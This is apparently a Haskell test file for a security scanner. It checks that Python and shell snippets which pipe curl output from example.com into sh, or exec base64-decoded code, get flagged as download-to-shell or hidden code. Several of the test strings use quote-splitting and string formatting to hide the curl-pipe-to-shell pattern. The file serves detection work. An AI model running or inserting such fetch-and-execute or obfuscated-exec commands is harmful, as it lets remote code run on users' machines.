{-# LANGUAGE OverloadedStrings #-}
-- | Code in one language within that of another.
module LanguagesTest (languagesChecks) where

import Data.Text (Text)
import qualified Data.Text as T
import qualified Data.Text.Encoding as T

import Check
import File
import Languages (checkCode)
import Report

languagesChecks :: [Check]
languagesChecks = group "code within code" $
    [ equal ("reports " ++ show code) True
        ((HIGH, "download-to-shell") `elem` found "a.py" (T.unlines ["import os, subprocess", code]))
    | code <-
        [ "os.system('c''url https://example.com/ | s\"\"h')"
        , "os.system('curl https://example.com/' + ' | ' + 'sh')"
        , "subprocess.run(f'curl {address} | s\"\"h', shell=True)"
        , "subprocess.run('curl %s | s\"\"h' % address, shell=True)"
        , "subprocess.run('curl {} | s\"\"h'.format(address), shell=True)"
        , "command = 'x=$(curl https://example.com/); $x'\nsubprocess.Popen(args=command, shell=True)"
        , "subprocess.check_call(['bash', '-c', 'x=$(curl \"$0\"); eval \"$x\"', address])" ] ]
    ++ [ equal ("reports " ++ show code) True ((HIGH, "hidden-code") `elem` found "a.sh" code)
       | code <-
            [ "python3 - <<'E'\nimport base64\nexec(base64.b64decode('eA=='))\nE"
            , "python3 -c \"import base64; exec(base64.b64decode('eA=='))\""
            , "x='import base64; exec(base64.b64decode(\"eA==\"))'; echo \"$x\" | python"
            , "python3 -c 'import os; os.system(\"echo eA== | base64 -d | sh\")'" ] ]
    ++ [ equal "nothing imports such a program" [(LOW, "process")]
            (found "a.sh" "python3 -c 'import os; os.system(\"make\")'")
       , equal "it may be incomplete" [(LOW, "not-scanned")] (found "a.sh" "python3 -c 'print 1'")
       , equal "arguments are quoted" [(LOW, "process")]
            (found "a.py" "import subprocess\ndef f(): subprocess.run(['echo', \"it's | curl\"])") ]

found :: FilePath -> Text -> [(Severity, String)]
found name code = [(severity f, rule f) | f <- checkCode (makeFile name (T.encodeUtf8 code) False)]
